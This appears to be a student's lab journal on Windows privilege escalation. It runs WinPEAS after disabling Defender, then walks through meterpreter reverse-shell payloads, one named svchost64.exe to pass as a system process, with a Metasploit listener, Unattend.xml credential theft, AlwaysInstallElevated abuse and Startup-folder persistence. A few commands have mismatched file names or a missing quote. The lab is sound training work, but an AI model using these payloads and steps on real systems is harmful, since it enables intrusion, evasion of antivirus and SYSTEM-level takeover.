* [[Home]]
## Task 1 - WinPEAS set up
**Screenshot of WinPEAS banner and initial execution**<br>
<img width="718" height="438" alt="{2BCED74F-F370-4100-B2A0-FD9A7BB89648}" src="https://github.com/user-attachments/assets/3b225e17-d423-42fc-9dbc-c95ccd7df0c5" /><br>
**Screenshot of the color-coded output summary**<br>
<img width="454" height="88" alt="{29D8F903-5EF7-4A89-82B6-D1E4C5053597}" src="https://github.com/user-attachments/assets/e3e0843f-7039-4285-bf3d-ab956fa6aa28" /><br>
**Output file saved as winpeas_output_[yourname].txt**<br>
<img width="741" height="152" alt="{2992123A-DD69-4C27-942A-DC765E67A52D}" src="https://github.com/user-attachments/assets/da73b336-d9c9-42c1-8748-fb8825dfd456" />

**Document the command(s) used to run WinPEAS in your Tech Journal**<br>
I could not download winPEAS.ps1 on windows because it kept flagging it as a virus so I used my kali machine to download it instead.<br>
To get it to my windows machine I opened a connection on port 8000 and curled it from my windows machine.<br>
**Commands:**<br>
ON KALI:<br>
```python3 -m http.server 8000```<br> 

ON WIN: <br>
```
Set-MpPreference -DisableRealtimeMonitoring $true 
curl.exe http://<KALI_IP>:8000/winPEAS.ps1 -o winPEAS.ps1 
Set-ExecutionPolicy -ExecutionPolicy Bypass -Scope CurrentUser
.\winPEAS.ps1 | Tee-Object -FilePath winpeas_output_[name].txt
```
### Questions to Answer:<br>
**What hash algorithm does WinPEAS use for verification? What is the file hash?**<br>
* Algorithm: SHA256<br>
* File hash: 20122bf2bb2ec53bf6d5b83d55bc8aad23eeda3c78c8223be3805566aea5cb42<br>

**What does the RED/YELLOW/GREEN color coding indicate?**<br>
* RED: Special privileges or a misconfiguration
* YELLOW: Links
* GREEN: Protection is enabled

**How long did the full scan take? What factors affect scan duration?**<br>
A while, it would be affected by hardware and the scope of the scan.<br>

**Notes:**<br>
General info:<br>
Kali IP: 10.0.17.39<br>
Windows IP: 10.0.17.56<br>

## Task 2 - Make VM vulnerable
**1. Document the bypass method.**<br>
* Gave Bypass to CurrentUser only because it has a minimal footprint.<br>

**2. Document the 10 vulnerabilities to explain how it elevates privileges. This should explain what specific weakness is being exploited.**<br>
**3. Provide links to  resources that show how to exploit the vulnerabilities.**<br>
**4. Write a short summary on how to exploit each vulnerability.**<br>
**5. Write a short summary on how to fix each vulnerability.**<br>

### 10 Vulnerabilities
*Note: All info was listed previously but I accidentally deleted it and I didn't feel like writing it all again so this is a much more concise summary of each vulnerability
| # | Vulnerability | Weakness Exploited  |
|-|-|-|
| 1 | Unquoted Service Path | Windows parses unquoted paths with spaces token-by-token, trying each break point as a possible executable |
| 2 | AlwaysInstallElevated | Registry policy makes ALL .msi installs run as SYSTEM regardless of user privilege | 
| 3 | Weak Service Permissions | Any user can reconfigure the service's binary path via sc config | 
| 4 | Weak Registry Permissions | Any user can write to the service's registry key, changing its ImagePath | 
| 5 | DLL Hijaking | Service loads DLLs from a directory writable by any user | 
| 6 | Missing Service Binary | Service points to a binary path that doesn't exist; anyone can drop one there | 
| 7 | Writable PATH Directory | A directory earlier in system PATH than legitimate binaries is user-writable | 
| 8 | Startup Folder Permissions | All users can write to a folder whose contents auto-run at login | 
| 9 | Unattend.xml | Deployment file left on disk with plaintext admin credentials | 
| 10 | Vulnerable Schedule Task | Task runs elevated but points to an unquoted/user-writable binary path |

## Task 3 - WinPEAS finds vulnerabilities
* Not working so will skip (for now)<br>

## Task 4 - Exploitation

### Creating a regular 64 bit exe for Startup folder as well as a MSI for AlwaysInstallElevated.
```
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<KALI_IP> LPORT=PORT -f exe > svchost64.exe
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<KALI_IP> LPORT=PORT -f msi > elevate.msi
```
PORT=your port of choice, probably 4444<br>

Set up another connection and curl the files:<br>
KALI:<br>
```
python3 -m http.server 8000
```
WINDOWS:<br>
```
curl.exe http://<KALI_IP>:8000/svchost.exe -o svchost64.exe
curl.exe http://<KALI_IP>:8000/elevate.msi -o elevate.msi
```
Now back on Kali, open msf console:
```
msfconsole -q
```
In the msfconsole:
```
jobs -K 
use exploit/multi/handler
set payload windows/x64/meterpreter/reverse_tcp
set LHOST <IP>
set LPORT <PORT>
set ExitOnSession false
exploit -j
```
If you want to confirm it's running in the background:
```
jobs
```
You should see something like this:<br>
<img width="613" height="120" alt="{74B16F51-2B90-4444-AAD9-7198568930CF}" src="https://github.com/user-attachments/assets/dbadf0eb-95d8-4fc4-a18e-80e7d2d1e2fc" />
## Exploiting Privileges 

***

### Exploit 1 - Unattend.xml
* First find your Unattend.xml file<br>
* Search through the `C:\Windows\Panther` directory using `dir` 
   - Eventually you will find `Unattened.xml`<br>
* Output of `type C:\Windows\Panther\Unattend\Unattended.xml:`<br>
<img width="500" height="441" alt="image" src="https://github.com/user-attachments/assets/34ae4734-aca1-42a3-948b-042d6fa6f8de" /><br>
* In plaintext you can see Password, AutoLogon, and Administrator
      - Sometimes you will need to decode in Base64
* To test these credentials, execute `runas /user:Administrator cmd.exe`
* Enter the passwords you found and try to login, if successful it will immediately open the terminal.
* proof of login:<br>
<img width="293" height="48" alt="image" src="https://github.com/user-attachments/assets/7ab12de6-059c-412f-8c6a-11e3d2255866" /><br>

### Notes
* My administrator account was not activated so I opened an elevated powershell to activate it with the command `net user Administrator /active:yes`
* This step would not be possible in the real world but it still shows the exploit regardless
***

### Exploit 2 - AlwaysInstallElevated
* Confirm registry keys are set on Windows<br>
```
Get-ItemProperty "HKLM:\SOFTWARE\Policies\Microsoft\Windows\Installer" -Name AlwaysInstallElevated
Get-ItemProperty "HKCU:\SOFTWARE\Policies\Microsoft\Windows\Installer" -Name AlwaysInstallElevated
```

**BUG:**
The HKCU file was not there so I added it with the following command in an elevated powershell window.<br>
`reg add "HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer" /v AlwaysInstallElevated /t REG_DWORD /d 1 /f`<br>
There was an issue during the vulnerable VM set up because the HKLM and HKCU files were assigned to the administrator, not champuser. This did not matter for HKLM because it is machine-wide, HKCU is not. Since AlwaysInstallelevated require both keys, the exploit is not fully set up until you add the HKCU key.<br>

* They should both be set to 1
* Run this command to activate elevate.msi:<br>
`msiexec /quiet /qn /i "C:\Users\champuser\Desktop\elevate.msi`<br>
* After executing, immediately check kali for the feedback:<br>
<img width="786" height="100" alt="image" src="https://github.com/user-attachments/assets/6555ca18-3639-4f08-a3d3-60cac4c5bbb0" /><br>
* This is an open session.<br>
* To confirm SYSTEM, enter:<br>
```
sessions -i 1
getuid
```
Proof of SYSTEM access:<br>
<img width="368" height="41" alt="image" src="https://github.com/user-attachments/assets/80936185-b19b-409a-9341-15067674e494" /><br>
* To put the session away, run in the msfconsole `background`<br>
***

### Exploit 3 - Startup Folder
* After curling svchost64.exe onto your windows machine, copy it to the all-users start up folder<br>
`Copy-Item .\svchost64.exe "C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp\svchost64.exe"`
* Confirm it landed there<br>
`dir "C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp\"`
* Trigger it by signing out and signing in again.<br>
* After a couple seconds, check Kali<br>
<img width="785" height="92" alt="image" src="https://github.com/user-attachments/assets/f1dce511-a57a-4649-9020-999b59aea721" /><br>
* Another session has opened!
* Run the following commands<br>
```
sessions -i 2
getuid
sysinfo
```
Output:<br>
<img width="532" height="262" alt="image" src="https://github.com/user-attachments/assets/10c1f8c9-5dfc-424f-a67a-90a7280e2b6d" />